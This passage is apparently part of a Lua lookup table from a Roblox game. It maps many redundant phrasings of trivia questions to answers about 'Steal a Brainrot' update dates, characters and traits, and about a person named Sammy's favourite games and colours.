    ["divine admin release year"] = "2026",
    ["divine admin year"] = "2026",
    ["divine fuse"] = "divinefuse",
    ["divine fuse date"] = "march2026",
    ["divine fuse day"] = "7",
    ["divine fuse machine"] = "divinefuse",
    ["divine fuse machine date"] = "march2026",
    ["divine fuse machine day"] = "7",
    ["divine fuse machine month"] = "march",
    ["divine fuse machine release"] = "march2026",
    ["divine fuse machine release date"] = "march2026",
    ["divine fuse machine release day"] = "7",
    ["divine fuse machine release month"] = "march",
    ["divine fuse machine release year"] = "2026",
    ["divine fuse machine year"] = "2026",
    ["divine fuse month"] = "march",
    ["divine fuse release"] = "march2026",
    ["divine fuse release date"] = "march2026",
    ["divine fuse release day"] = "7",
    ["divine fuse release month"] = "march",
    ["divine fuse release year"] = "2026",
    ["divine fuse year"] = "2026",
    ["divine halo trait"] = "halo",
    ["divine halo trait date"] = "february2026",
    ["divine halo trait month"] = "february",
    ["divine halo trait release"] = "february2026",
    ["divine halo trait release date"] = "february2026",
    ["divine halo trait release month"] = "february",
    ["divine halo trait release year"] = "2026",
    ["divine halo trait year"] = "2026",
    ["divine mutation"] = "divine",
    ["divine mutation date"] = "february2026",
    ["divine mutation day"] = "21",
    ["divine mutation month"] = "february",
    ["divine mutation release"] = "february2026",
    ["divine mutation release date"] = "february2026",
    ["divine mutation release day"] = "21",
    ["divine mutation release month"] = "february",
    ["divine mutation release year"] = "2026",
    ["divine mutation year"] = "2026",
    ["divinefuse"] = "divinefuse",
    ["dog"] = "rocky",
    ["dog name"] = "rocky",
    ["dogs name"] = "rocky",
    ["draculino"] = "draculino",
    ["draculino color"] = "black",
    ["draculino island"] = "caveisland",
    ["dragon"] = "dragoncannelloni",
    ["dragon aquanini color"] = "blue",
    ["dragon cannelloni color"] = "yellow",
    ["dragon cannelloni egg"] = "dragonegg",
    ["dragon gingerini color"] = "brown",
    ["dragonaquanini"] = "blue",
    ["dragoncannelloni"] = "dragoncannelloni",
    ["dragonegg"] = "dragonegg",
    ["dragonfrutini"] = "torrtuginnidragonfrutini",
    ["dragongingerini"] = "brown",
    ["duels"] = "january2026",
    ["duels date"] = "january2026",
    ["duels day"] = "10",
    ["duels machine"] = "january2026",
    ["duels machine date"] = "january2026",
    ["duels machine day"] = "10",
    ["duels machine month"] = "january",
    ["duels machine release"] = "january2026",
    ["duels machine release date"] = "january2026",
    ["duels machine release day"] = "10",
    ["duels machine release month"] = "january",
    ["duels machine release year"] = "2026",
    ["duels machine year"] = "2026",
    ["duels month"] = "january",
    ["duels release"] = "january2026",
    ["duels release date"] = "january2026",
    ["duels release day"] = "10",
    ["duels release month"] = "january",
    ["duels release year"] = "2026",
    ["duels update"] = "january2026",
    ["duels update date"] = "january2026",
    ["duels update day"] = "10",
    ["duels update month"] = "january",
    ["duels update release"] = "january2026",
    ["duels update release date"] = "january2026",
    ["duels update release day"] = "10",
    ["duels update release month"] = "january",
    ["duels update release year"] = "2026",
    ["duels update year"] = "2026",
    ["duels year"] = "2026",
    ["easter"] = "easter",
    ["egg for dragon cannelloni"] = "dragonegg",
    ["egg incubator"] = "april2026",
    ["egg incubator date"] = "april2026",
    ["egg incubator day"] = "4",
    ["egg incubator month"] = "april",
    ["egg incubator release"] = "april2026",
    ["egg incubator release date"] = "april2026",
    ["egg incubator release day"] = "4",
    ["egg incubator release month"] = "april",
    ["egg incubator release year"] = "2026",
    ["egg incubator year"] = "2026",
    ["egg trait incubator"] = "april2026",
    ["egg trait incubator date"] = "april2026",
    ["egg trait incubator day"] = "4",
    ["egg trait incubator month"] = "april",
    ["egg trait incubator release"] = "april2026",
    ["egg trait incubator release date"] = "april2026",
    ["egg trait incubator release day"] = "4",
    ["egg trait incubator release month"] = "april",
    ["egg trait incubator release year"] = "2026",
    ["egg trait incubator year"] = "2026",
    ["eggcity"] = "eggcity",
    ["eid"] = "eid",
    ["elefanto"] = "elefantofrigo",
    ["elefanto frigo color"] = "gray",
    ["elefantofrigo"] = "gray",
    ["emperor"] = "emperor",
    ["enemy"] = "jandel",
    ["escapetsunami"] = "escapetsunami",
    ["esok sekolah"] = "esoksekolah",
    ["esoksekolah"] = "esoksekolah",
    ["event from money ritual"] = "moneymoneypuggy",
    ["event from new ritual"] = "moneymoneypuggy",
    ["event from the money ritual"] = "moneymoneypuggy",
    ["event money"] = "moneymoneypuggy",
    ["event puggy"] = "moneymoneypuggy",
    ["exist count of strawberry elephant"] = "2348",
    ["exist count of strawberry elephants"] = "2348",
    ["expensive"] = "spyderelephant",
    ["expensive brainrot"] = "spyderelephant",
    ["explosive"] = "explosive",
    ["extinct"] = "extinct",
    ["extinct event trait"] = "extinct",
    ["extinct event trait date"] = "september2025",
    ["extinct event trait day"] = "13",
    ["extinct event trait month"] = "september",
    ["extinct event trait release"] = "september2025",
    ["extinct event trait release date"] = "september2025",
    ["extinct event trait release day"] = "13",
    ["extinct event trait release month"] = "september",
    ["extinct event trait release year"] = "2025",
    ["extinct event trait year"] = "2025",
    ["extinct trait"] = "extinct",
    ["extinct trait date"] = "september2025",
    ["extinct trait day"] = "13",
    ["extinct trait month"] = "september",
    ["extinct trait release"] = "september2025",
    ["extinct trait release date"] = "september2025",
    ["extinct trait release day"] = "13",
    ["extinct trait release month"] = "september",
    ["extinct trait release year"] = "2025",
    ["extinct trait year"] = "2025",
    ["fat sammy"] = "fatsammy",
    ["fat sammy date"] = "august2025",
    ["fat sammy day"] = "12",
    ["fat sammy month"] = "august",
    ["fat sammy npc"] = "fatsammy",
    ["fat sammy npc date"] = "august2025",
    ["fat sammy npc day"] = "12",
    ["fat sammy npc month"] = "august",
    ["fat sammy npc release"] = "august2025",
    ["fat sammy npc release date"] = "august2025",
    ["fat sammy npc release day"] = "12",
    ["fat sammy npc release month"] = "august",
    ["fat sammy npc release year"] = "2025",
    ["fat sammy npc year"] = "2025",
    ["fat sammy release"] = "august2025",
    ["fat sammy release date"] = "august2025",
    ["fat sammy release day"] = "12",
    ["fat sammy release month"] = "august",
    ["fat sammy release year"] = "2025",
    ["fat sammy year"] = "2025",
    ["fatsammy"] = "fatsammy",
    ["fav brainrot"] = "meowl",
    ["fav color"] = "blue",
    ["fav food"] = "taco",
    ["fav game"] = "fortnite",
    ["fav mutation"] = "galaxy",
    ["fav mutation date"] = "august2025",
    ["fav mutation day"] = "23",
    ["fav mutation month"] = "august",
    ["fav mutation of sammy"] = "galaxy",
    ["fav mutation release"] = "august2025",
    ["fav mutation release date"] = "august2025",
    ["fav mutation release day"] = "23",
    ["fav mutation release month"] = "august",
    ["fav mutation release year"] = "2025",
    ["fav mutation year"] = "2025",
    ["fav number"] = "67",
    ["fav number of sammy"] = "67",
    ["fav phone"] = "iphone",
    ["favorite artist"] = "drake",
    ["favorite brainrot"] = "meowl",
    ["favorite color"] = "blue",
    ["favorite food"] = "taco",
    ["favorite fortnite"] = "robabankobby",
    ["favorite game"] = "fortnite",
    ["favorite mutation"] = "galaxy",
    ["favorite mutation date"] = "august2025",
    ["favorite mutation day"] = "23",
    ["favorite mutation month"] = "august",
    ["favorite mutation of sammy"] = "galaxy",
    ["favorite mutation release"] = "august2025",
    ["favorite mutation release date"] = "august2025",
    ["favorite mutation release day"] = "23",
    ["favorite mutation release month"] = "august",
    ["favorite mutation release year"] = "2025",
    ["favorite mutation year"] = "2025",
    ["favorite number"] = "67",
    ["favorite number of sammy"] = "67",
    ["favorite phone"] = "iphone",
    ["favorite singer"] = "drake",
    ["favourite artist"] = "drake",
    ["favourite brainrot"] = "meowl",
    ["favourite color"] = "blue",
    ["favourite food"] = "taco",
    ["favourite fortnite"] = "robabankobby",
    ["favourite game"] = "fortnite",
    ["favourite mutation"] = "galaxy",
    ["favourite mutation date"] = "august2025",
    ["favourite mutation day"] = "23",
    ["favourite mutation month"] = "august",
    ["favourite mutation of sammy"] = "galaxy",
    ["favourite mutation release"] = "august2025",
    ["favourite mutation release date"] = "august2025",
    ["favourite mutation release day"] = "23",
    ["favourite mutation release month"] = "august",
    ["favourite mutation release year"] = "2025",
    ["favourite mutation year"] = "2025",
    ["favourite number"] = "67",
    ["favourite number of sammy"] = "67",
    ["favourite phone"] = "iphone",
    ["favourite singer"] = "drake",
    ["fifth fuse"] = "summerfuse",
    ["fifth fuse date"] = "may2026",
    ["fifth fuse day"] = "23",
    ["fifth fuse machine"] = "summerfuse",
    ["fifth fuse machine date"] = "may2026",
    ["fifth fuse machine day"] = "23",
    ["fifth fuse machine month"] = "may",
    ["fifth fuse machine release"] = "may2026",
    ["fifth fuse machine release date"] = "may2026",
    ["fifth fuse machine release day"] = "23",
    ["fifth fuse machine release month"] = "may",
    ["fifth fuse machine release year"] = "2026",
    ["fifth fuse machine year"] = "2026",
    ["fifth fuse month"] = "may",
    ["fifth fuse release"] = "may2026",
    ["fifth fuse release date"] = "may2026",
    ["fifth fuse release day"] = "23",
    ["fifth fuse release month"] = "may",
    ["fifth fuse release year"] = "2026",
    ["fifth fuse year"] = "2026",
    ["fifth og"] = "johnpork",
    ["fifth og brainrot"] = "johnpork",
    ["fire"] = "fire",
    ["fire trait"] = "fire",
    ["fire trait date"] = "june2025",
    ["fire trait month"] = "june",
    ["fire trait release"] = "june2025",
    ["fire trait release date"] = "june2025",
    ["fire trait release month"] = "june",
    ["fire trait release year"] = "2025",
    ["fire trait year"] = "2025",
    ["firework"] = "firework",
    ["firework trait"] = "firework",
    ["firework trait date"] = "july2025",
    ["firework trait day"] = "4",
    ["firework trait month"] = "july",
    ["firework trait release"] = "july2025",
    ["firework trait release date"] = "july2025",
    ["firework trait release day"] = "4",
    ["firework trait release month"] = "july",
    ["firework trait release year"] = "2025",
    ["firework trait year"] = "2025",
    ["fireworks"] = "fireworks",
    ["first bee"] = "beeloco",
    ["first bee brainrot"] = "beeloco",
    ["first bee brainrot in game"] = "beeloco",
    ["first bee brainrot in sab"] = "beeloco",
    ["first bee brainrot in the"] = "beeloco",
    ["first bee brainrot in the game"] = "beeloco",
    ["first bee in game"] = "beeloco",
    ["first bee in sab"] = "beeloco",
    ["first bee in the game"] = "beeloco",
    ["first bee lucky"] = "beeloco",
    ["first bee lucky block"] = "beeloco",
    ["first bee lucky block brainrot"] = "beeloco",
    ["first bee shop"] = "beeloco",
    ["first bee shop brainrot"] = "beeloco",
    ["first bee update"] = "beeloco",
    ["first bee update brainrot"] = "beeloco",
    ["first brainrot"] = "noobinipizzanini",
    ["first brainrot god"] = "tralalerotralala",
    ["first brainrot that got removed"] = "tungtungtungsahur",
    ["first brainrot that was reworked"] = "sammynispyderini",
    ["first craft"] = "september2025",
    ["first craft date"] = "september2025",
    ["first craft day"] = "6",
    ["first craft machine"] = "september2025",
    ["first craft machine date"] = "september2025",
    ["first craft machine day"] = "6",
    ["first craft machine month"] = "september",
    ["first craft machine release"] = "september2025",
    ["first craft machine release date"] = "september2025",
    ["first craft machine release day"] = "6",
    ["first craft machine release month"] = "september",
    ["first craft machine release year"] = "2025",
    ["first craft machine year"] = "2025",
    ["first craft month"] = "september",
    ["first craft release"] = "september2025",
    ["first craft release date"] = "september2025",
    ["first craft release day"] = "6",
    ["first craft release month"] = "september",
    ["first craft release year"] = "2025",
    ["first craft year"] = "2025",
    ["first fuse"] = "lafusemachine",
    ["first fuse date"] = "august2025",
    ["first fuse day"] = "1",
    ["first fuse machine"] = "lafusemachine",
    ["first fuse machine date"] = "august2025",
    ["first fuse machine day"] = "1",
    ["first fuse machine month"] = "august",
    ["first fuse machine release"] = "august2025",
    ["first fuse machine release date"] = "august2025",
    ["first fuse machine release day"] = "1",
    ["first fuse machine release month"] = "august",
    ["first fuse machine release year"] = "2025",
    ["first fuse machine year"] = "2025",
    ["first fuse month"] = "august",
    ["first fuse release"] = "august2025",
    ["first fuse release date"] = "august2025",
    ["first fuse release day"] = "1",
    ["first fuse release month"] = "august",
    ["first fuse release year"] = "2025",
    ["first fuse year"] = "2025",
    ["first game"] = "crabgame",
    ["first game played"] = "crabgame",
    ["first gear"] = "bat",
    ["first god"] = "tralalerotralala",
    ["first item"] = "bat",
    ["first lucky block"] = "july2025",
    ["first lucky block date"] = "july2025",
    ["first lucky block day"] = "12",
    ["first lucky block month"] = "july",
    ["first lucky block release"] = "july2025",
    ["first lucky block release date"] = "july2025",
    ["first lucky block release day"] = "12",
    ["first lucky block release month"] = "july",
    ["first lucky block release year"] = "2025",
    ["first lucky block year"] = "2025",
    ["first machine"] = "rainbowmachine",
    ["first machine added"] = "rainbowmachine",
    ["first machine added date"] = "june2025",
    ["first machine added day"] = "21",
    ["first machine added month"] = "june",
    ["first machine added release"] = "june2025",
    ["first machine added release date"] = "june2025",
    ["first machine added release day"] = "21",
    ["first machine added release month"] = "june",
    ["first machine added release year"] = "2025",
    ["first machine added to sab"] = "rainbowmachine",
    ["first machine added to sab date"] = "june2025",
    ["first machine added to sab day"] = "21",
    ["first machine added to sab month"] = "june",
    ["first machine added to sab release"] = "june2025",
    ["first machine added to sab release date"] = "june2025",
    ["first machine added to sab release day"] = "21",
    ["first machine added to sab release month"] = "june",
    ["first machine added to sab release year"] = "2025",
    ["first machine added to sab year"] = "2025",
    ["first machine added to the game"] = "rainbowmachine",
    ["first machine added to the game date"] = "june2025",
    ["first machine added to the game day"] = "21",
    ["first machine added to the game month"] = "june",
    ["first machine added to the game release"] = "june2025",
    ["first machine added to the game release date"] = "june2025",
    ["first machine added to the game release day"] = "21",
    ["first machine added to the game release month"] = "june",
    ["first machine added to the game release year"] = "2025",
    ["first machine added to the game year"] = "2025",
    ["first machine added year"] = "2025",
    ["first machine date"] = "june2025",
    ["first machine day"] = "21",
    ["first machine game"] = "rainbowmachine",
    ["first machine in game"] = "rainbowmachine",
    ["first machine in game date"] = "june2025",
    ["first machine in game day"] = "21",
    ["first machine in game month"] = "june",
    ["first machine in game release"] = "june2025",
    ["first machine in game release date"] = "june2025",
    ["first machine in game release day"] = "21",
    ["first machine in game release month"] = "june",
    ["first machine in game release year"] = "2025",
    ["first machine in game year"] = "2025",
    ["first machine in sab"] = "rainbowmachine",
    ["first machine in sab date"] = "june2025",
    ["first machine in sab day"] = "21",
    ["first machine in sab month"] = "june",
    ["first machine in sab release"] = "june2025",
    ["first machine in sab release date"] = "june2025",
    ["first machine in sab release day"] = "21",
    ["first machine in sab release month"] = "june",
    ["first machine in sab release year"] = "2025",
    ["first machine in sab year"] = "2025",
    ["first machine in the game"] = "rainbowmachine",
    ["first machine in the game date"] = "june2025",
    ["first machine in the game day"] = "21",
    ["first machine in the game month"] = "june",
    ["first machine in the game release"] = "june2025",
    ["first machine in the game release date"] = "june2025",
    ["first machine in the game release day"] = "21",
    ["first machine in the game release month"] = "june",
    ["first machine in the game release year"] = "2025",
    ["first machine in the game year"] = "2025",
    ["first machine month"] = "june",
    ["first machine release"] = "june2025",
    ["first machine release date"] = "june2025",
    ["first machine release day"] = "21",
    ["first machine release month"] = "june",
    ["first machine release year"] = "2025",
    ["first machine sab"] = "rainbowmachine",
    ["first machine year"] = "2025",
    ["first name of first og"] = "strawberryelephant",
    ["first name og"] = "strawberryelephant",
    ["first og"] = "strawberryelephant",
    ["first og brainrot"] = "strawberryelephant",
    ["first og brainrot in game"] = "strawberryelephant",
    ["first og brainrot in the game"] = "strawberryelephant",
    ["first og brainrot name"] = "strawberryelephant",
    ["first og in game"] = "strawberryelephant",
    ["first og in the game"] = "strawberryelephant",
    ["first og name"] = "strawberryelephant",
    ["first removed brainrot"] = "tungtungtungsahur",
    ["first reworked brainrot"] = "sammynispyderini",
    ["first ritual"] = "comet",
    ["first secret"] = "lavaccasaturnosaturnita",
    ["first secret brainrot"] = "lavaccasaturnosaturnita",
    ["first secret in sab"] = "lavaccasaturnosaturnita",
    ["first secret in sub"] = "lavaccasaturnosaturnita",
    ["first secret in the game"] = "lavaccasaturnosaturnita",
    ["first secret in the game brainrot"] = "lavaccasaturnosaturnita",
    ["first secret sab"] = "lavaccasaturnosaturnita",
    ["first snake"] = "hydraserpent",
    ["first snake added"] = "hydraserpent",
    ["first snake brainrot"] = "hydraserpent",
    ["first snake brainrot added"] = "hydraserpent",
    ["first snake brainrot ever added"] = "hydraserpent",
    ["first snake brainrot in game"] = "hydraserpent",
    ["first snake brainrot in sab"] = "hydraserpent",
    ["first snake brainrot in the game"] = "hydraserpent",
    ["first snake brainrot that was added"] = "hydraserpent",
    ["first snake brainrot that was ever added"] = "hydraserpent",
    ["first snake ever added"] = "hydraserpent",
    ["first snake in game"] = "hydraserpent",
    ["first snake in sab"] = "hydraserpent",
    ["first snake in the game"] = "hydraserpent",
    ["first snake that was added"] = "hydraserpent",
    ["first snake that was ever added"] = "hydraserpent",
    ["first taco"] = "tipitopitaco",
    ["first taco brainrot"] = "tipitopitaco",
    ["first taco brainrot in the game"] = "tipitopitaco",
    ["first taco in the game"] = "tipitopitaco",
    ["first taco merchant"] = "sammynitruckini",
    ["first taco secret"] = "lacucaracha",
    ["first weapon"] = "bat",
    ["flying b"] = "flyingbee",
    ["flying b gear"] = "flyingbee",
    ["flying bee"] = "flyingbee",
    ["flying bee gear"] = "flyingbee",
    ["flyingbee"] = "flyingbee",
    ["flyingbee gear"] = "flyingbee",
    ["food"] = "food",
    ["fortnite"] = "fortnite",
    ["fortnite obby"] = "robabankobby",
    ["fourth 3 headed"] = "hydraserpent",
    ["fourth 3 headed brainrot"] = "hydraserpent",
    ["fourth 3 headed brainrot added"] = "hydraserpent",
    ["fourth 3 headed brainrot in game"] = "hydraserpent",
    ["fourth 3 headed brainrot in the game"] = "hydraserpent",
    ["fourth best taco merchant"] = "burritobat",
    ["fourth fuse"] = "divinefuse",
    ["fourth fuse date"] = "march2026",
    ["fourth fuse day"] = "7",
    ["fourth fuse machine"] = "divinefuse",
    ["fourth fuse machine date"] = "march2026",
    ["fourth fuse machine day"] = "7",
    ["fourth fuse machine month"] = "march",
    ["fourth fuse machine release"] = "march2026",
    ["fourth fuse machine release date"] = "march2026",
    ["fourth fuse machine release day"] = "7",
    ["fourth fuse machine release month"] = "march",
    ["fourth fuse machine release year"] = "2026",
    ["fourth fuse machine year"] = "2026",
    ["fourth fuse month"] = "march",
    ["fourth fuse release"] = "march2026",
    ["fourth fuse release date"] = "march2026",
    ["fourth fuse release day"] = "7",
    ["fourth fuse release month"] = "march",
    ["fourth fuse release year"] = "2026",
    ["fourth fuse year"] = "2026",
    ["fourth headed"] = "hydraserpent",
    ["fourth og"] = "headlesshorseman",
    ["fourth og brainrot"] = "headlesshorseman",
    ["fourth taco merchant"] = "burritobat",
    ["fourth three headed"] = "hydraserpent",
    ["fourth three headed brainrot"] = "hydraserpent",
    ["fourth three headed brainrot added"] = "hydraserpent",
    ["fourth three headed brainrot in game"] = "hydraserpent",
    ["fourth three headed brainrot in sab"] = "hydraserpent",
    ["fourth three headed brainrot in the game"] = "hydraserpent",
    ["friend food name"] = "steak",
    ["friend that is a youtuber that has food in his name"] = "steak",
    ["friend that is a youtuber that has food in name"] = "steak",
    ["friend that is a youtuber with food"] = "steak",
    ["friend that is a youtuber with food in his name"] = "steak",
    ["friend that is a youtuber with food in name"] = "steak",
    ["friend with food in his name"] = "steak",
    ["friend with food in name"] = "steak",
    ["friend youtuber"] = "steak",
    ["friend youtuber food"] = "steak",
    ["friend youtuber that has food in his name"] = "steak",
    ["friend youtuber with food in his name"] = "steak",
    ["frigo"] = "elefantofrigo",
    ["from what egg can you get dragon cannelloni"] = "dragonegg",
    ["from what egg can you obtain dragon cannelloni"] = "dragonegg",
    ["from what egg you can get dragon cannelloni"] = "dragonegg",
    ["from what egg you can obtain dragon cannelloni"] = "dragonegg",
    ["from what island can you obtain draculino"] = "caveisland",
    ["from what island you can obtain draculino"] = "caveisland",
    ["from which egg can you obtain dragon cannelloni"] = "dragonegg",
    ["full name"] = "sammy",
    ["fuse"] = "lafusemachine",
    ["fuse date"] = "august2025",
    ["fuse day"] = "1",
    ["fuse machine"] = "lafusemachine",
    ["fuse machine coming next"] = "hauntedfuse",
    ["fuse machine date"] = "august2025",
    ["fuse machine day"] = "1",
    ["fuse machine month"] = "august",
    ["fuse machine original"] = "lafusemachine",
    ["fuse machine original date"] = "august2025",
    ["fuse machine original day"] = "1",
    ["fuse machine original month"] = "august",
    ["fuse machine original release"] = "august2025",
    ["fuse machine original release date"] = "august2025",
    ["fuse machine original release day"] = "1",
    ["fuse machine original release month"] = "august",
    ["fuse machine original release year"] = "2025",
    ["fuse machine original year"] = "2025",
    ["fuse machine release"] = "august2025",
    ["fuse machine release date"] = "august2025",
    ["fuse machine release day"] = "1",
    ["fuse machine release month"] = "august",
    ["fuse machine release year"] = "2025",
    ["fuse machine return"] = "january2026",
    ["fuse machine return date"] = "january2026",
    ["fuse machine return day"] = "24",
    ["fuse machine return month"] = "january",
    ["fuse machine return release"] = "january2026",
    ["fuse machine return release date"] = "january2026",
    ["fuse machine return release day"] = "24",
    ["fuse machine return release month"] = "january",
    ["fuse machine return release year"] = "2026",
    ["fuse machine return year"] = "2026",
    ["fuse machine year"] = "2025",
    ["fuse month"] = "august",
    ["fuse release"] = "august2025",
    ["fuse release date"] = "august2025",
    ["fuse release day"] = "1",
    ["fuse release month"] = "august",
    ["fuse release year"] = "2025",
    ["fuse return"] = "january2026",
    ["fuse return date"] = "january2026",
    ["fuse return day"] = "24",
    ["fuse return month"] = "january",
    ["fuse return release"] = "january2026",
    ["fuse return release date"] = "january2026",
    ["fuse return release day"] = "24",
    ["fuse return release month"] = "january",
    ["fuse return release year"] = "2026",
    ["fuse return year"] = "2026",
    ["fuse year"] = "2025",
    ["futbol"] = "futbol",
    ["galactic"] = "galactic",
    ["galaxy"] = "galaxy",
    ["galaxy date"] = "august2025",
    ["galaxy day"] = "23",
    ["galaxy month"] = "august",
    ["galaxy mutation"] = "galaxy",
    ["galaxy mutation date"] = "august2025",
    ["galaxy mutation day"] = "23",
    ["galaxy mutation month"] = "august",
    ["galaxy mutation release"] = "august2025",
    ["galaxy mutation release date"] = "august2025",
    ["galaxy mutation release day"] = "23",
    ["galaxy mutation release month"] = "august",
    ["galaxy mutation release year"] = "2025",
    ["galaxy mutation year"] = "2025",
    ["galaxy release"] = "august2025",
    ["galaxy release date"] = "august2025",
    ["galaxy release day"] = "23",
    ["galaxy release month"] = "august",
    ["galaxy release year"] = "2025",
    ["galaxy year"] = "2025",
    ["game am i a competitive player at"] = "valorant",
    ["game am i competitive at"] = "valorant",
    ["game am i competitive in"] = "valorant",
    ["game am i competitive player at"] = "valorant",
    ["game better than 1 speed keyboard escape"] = "growagarden",
    ["game better than 1speedkeyboardescape"] = "growagarden",
    ["game competitive"] = "valorant",
    ["game created"] = "may2025",
    ["game created date"] = "may2025",
    ["game created day"] = "16",
    ["game created month"] = "may",
    ["game created release"] = "may2025",
    ["game created release date"] = "may2025",
    ["game created release day"] = "16",
    ["game created release month"] = "may",
    ["game created release year"] = "2025",
    ["game created year"] = "2025",
    ["game enjoy"] = "fortnite",
    ["game favorite"] = "fortnite",
    ["game favourite"] = "fortnite",
    ["game hate"] = "growagarden",
    ["game hate most"] = "growagarden",
    ["game hates"] = "growagarden",
    ["game hates most"] = "growagarden",
    ["game i am competitive at"] = "valorant",
    ["game i am competitive player at"] = "valorant",
    ["game i enjoy playing"] = "fortnite",
    ["game i hate"] = "growagarden",
    ["game i hate most"] = "growagarden",
    ["game i hate the most"] = "growagarden",
    ["game i like the most"] = "fortnite",
    ["game i like to play"] = "fortnite",
    ["game i love"] = "fortnite",
    ["game i love the most"] = "fortnite",
    ["game i love to play"] = "fortnite",
    ["game i play competitive"] = "valorant",
    ["game i play competitively"] = "valorant",
    ["game launched"] = "may2025",
    ["game launched date"] = "may2025",
    ["game launched day"] = "16",
    ["game launched month"] = "may",
    ["game launched release"] = "may2025",
    ["game launched release date"] = "may2025",
    ["game launched release day"] = "16",
    ["game launched release month"] = "may",
    ["game launched release year"] = "2025",
    ["game launched year"] = "2025",
    ["game like play"] = "fortnite",
    ["game likes play"] = "fortnite",
    ["game love"] = "fortnite",
    ["game love play"] = "fortnite",
    ["game loves"] = "fortnite",
    ["game loves play"] = "fortnite",
    ["game made"] = "may2025",
    ["game made date"] = "may2025",
    ["game made day"] = "16",
    ["game made month"] = "may",
    ["game made release"] = "may2025",
    ["game made release date"] = "may2025",
    ["game made release day"] = "16",
    ["game made release month"] = "may",
    ["game made release year"] = "2025",
    ["game made year"] = "2025",
    ["game release"] = "may2025",
    ["game release date"] = "may2025",
    ["game release day"] = "16",
    ["game release month"] = "may",
    ["game release release"] = "may2025",
    ["game release release date"] = "may2025",
    ["game release release day"] = "16",
    ["game release release month"] = "may",
    ["game release release year"] = "2025",
    ["game release year"] = "2025",
    ["game released"] = "may2025",
    ["game released date"] = "may2025",
    ["game released day"] = "16",
    ["game released month"] = "may",
    ["game released release"] = "may2025",
    ["game released release date"] = "may2025",
    ["game released release day"] = "16",
    ["game released release month"] = "may",
    ["game released release year"] = "2025",
    ["game released year"] = "2025",
    ["game sammy hates"] = "growagarden",
    ["game sammy hates most"] = "growagarden",
    ["game sammy hates the most"] = "growagarden",
    ["game sammy is competitive player at"] = "valorant",
    ["game sammy likes the most"] = "fortnite",
    ["game sammy likes to play"] = "fortnite",
    ["game sammy loves"] = "fortnite",
    ["game sammy loves the most"] = "fortnite",
    ["game sammy loves to play"] = "fortnite",
    ["game sammy plays competitively"] = "valorant",
    ["game that is better than 1 speed keyboard escape"] = "growagarden",
    ["game that is better than 1 speed keyboard escape is grow a garden"] = "growagarden",
    ["game that is better than 1 speed keyboard escape is growagarden"] = "growagarden",
    ["game that is better than 1speedkeyboardescape"] = "growagarden",
    ["game that is better than 1speedkeyboardescape is growagarden"] = "growagarden",
    ["game that is worse than grow a garden"] = "1speedkeyboardescape",
    ["game that is worse than grow a garden is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["game that is worse than grow a garden is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["game that is worse than growagarden"] = "1speedkeyboardescape",
    ["game that is worser than grow a garden"] = "1speedkeyboardescape",
    ["game that is worser than grow a garden is 1 speed keyboard escape"] = "1speedkeyboardescape",
    ["game that is worser than grow a garden is 1speedkeyboardescape"] = "1speedkeyboardescape",
    ["game that is worser than growagarden"] = "1speedkeyboardescape",
    ["game worse than grow a garden"] = "1speedkeyboardescape",
    ["game worse than growagarden"] = "1speedkeyboardescape",
    ["game worser than grow a garden"] = "1speedkeyboardescape",
    ["game worser than growagarden"] = "1speedkeyboardescape",
    ["garama"] = "garamaandmadundung",
    ["garama and madundung color"] = "gray",
    ["garamaandmadundung"] = "gray",
    ["garamaandmadungdung"] = "garamaandmadundung",
    ["gatito tacoto"] = "gattitotacoto",
    ["gattatino nyanino"] = "gattatinonyanino",
    ["gattatinonyanino"] = "gattatinonyanino",
    ["gattito tacoto"] = "gattitotacoto",
    ["gattitotacoto"] = "gattitotacoto",
    ["gingerbread"] = "dragongingerini",
    ["gingerbreaddragon"] = "dragongingerini",
    ["gingerini"] = "DragonGingerini",
    ["glitch"] = "glitch",
    ["glitch trait"] = "glitch",
    ["glitch trait date"] = "june2025",
    ["glitch trait month"] = "june",
    ["glitch trait release"] = "june2025",
    ["glitch trait release date"] = "june2025",
    ["glitch trait release month"] = "june",
    ["glitch trait release year"] = "2025",
    ["glitch trait year"] = "2025",
    ["glitched trait"] = "glitch",
    ["glitched trait date"] = "june2025",
    ["glitched trait month"] = "june",
    ["glitched trait release"] = "june2025",
    ["glitched trait release date"] = "june2025",
    ["glitched trait release month"] = "june",
    ["glitched trait release year"] = "2025",
    ["glitched trait year"] = "2025",
    ["gold strawberry elephant exist"] = "565",
    ["gold strawberry elephant exist count"] = "565",
    ["gold strawberry elephants exist"] = "565",
    ["granny"] = "granny",
    ["granny trait"] = "granny",
    ["granny trait date"] = "march2026",
    ["granny trait day"] = "21",
    ["granny trait month"] = "march",
    ["granny trait release"] = "march2026",
    ["granny trait release date"] = "march2026",
    ["granny trait release day"] = "21",
    ["granny trait release month"] = "march",
    ["granny trait release year"] = "2026",
    ["granny trait year"] = "2026",
    ["gray"] = "gray",
    ["green"] = "green",
    ["green egg trait"] = "greenegg",
    ["green egg trait date"] = "april2026",
    ["green egg trait month"] = "april",
    ["green egg trait release"] = "april2026",
    ["green egg trait release date"] = "april2026",
    ["green egg trait release month"] = "april",
    ["green egg trait release year"] = "2026",
    ["green egg trait year"] = "2026",
    ["greenballoon"] = "greenballoon",
    ["greenegg"] = "greenegg",
    ["griefshield"] = "griefshield",
    ["griffin"] = "griffin",
    ["griffin color"] = "white",
    ["group"] = "brazilianspyder",
    ["group hate"] = "secretverse",
    ["group hate most"] = "secretverse",
    ["group hates"] = "secretverse",
    ["group hates most"] = "secretverse",
    ["group i hate"] = "secretverse",
    ["group i hate most"] = "secretverse",
    ["group i hate the most"] = "secretverse",
    ["group sammy hates"] = "secretverse",
    ["group sammy hates most"] = "secretverse",
    ["group sammy hates the most"] = "secretverse",
    ["grow a garden"] = "growagarden",
    ["grow garden"] = "growagarden",
    ["growagarden"] = "growagarden",
    ["hair"] = "black",
    ["hair color"] = "black",
    ["hair colour"] = "black",
    ["halloween"] = "halloween",
    ["halloween fuse"] = "hauntedfuse",
    ["halloween fuse machine"] = "hauntedfuse",
    ["halo"] = "halo",
    ["halo trait"] = "halo",
    ["halo trait date"] = "february2026",
    ["halo trait month"] = "february",
    ["halo trait release"] = "february2026",
    ["halo trait release date"] = "february2026",
    ["halo trait release month"] = "february",
    ["halo trait release year"] = "2026",
    ["halo trait year"] = "2026",
    ["hardest brainrot"] = "spyderelephant",
    ["hardest brainrot in game"] = "spyderelephant",
    ["hardest brainrot in the game"] = "spyderelephant",
    ["hardest brainrot to find"] = "spyderelephant",
    ["hardest brainrot to get"] = "spyderelephant",
    ["hardest brainrot to get in game"] = "spyderelephant",
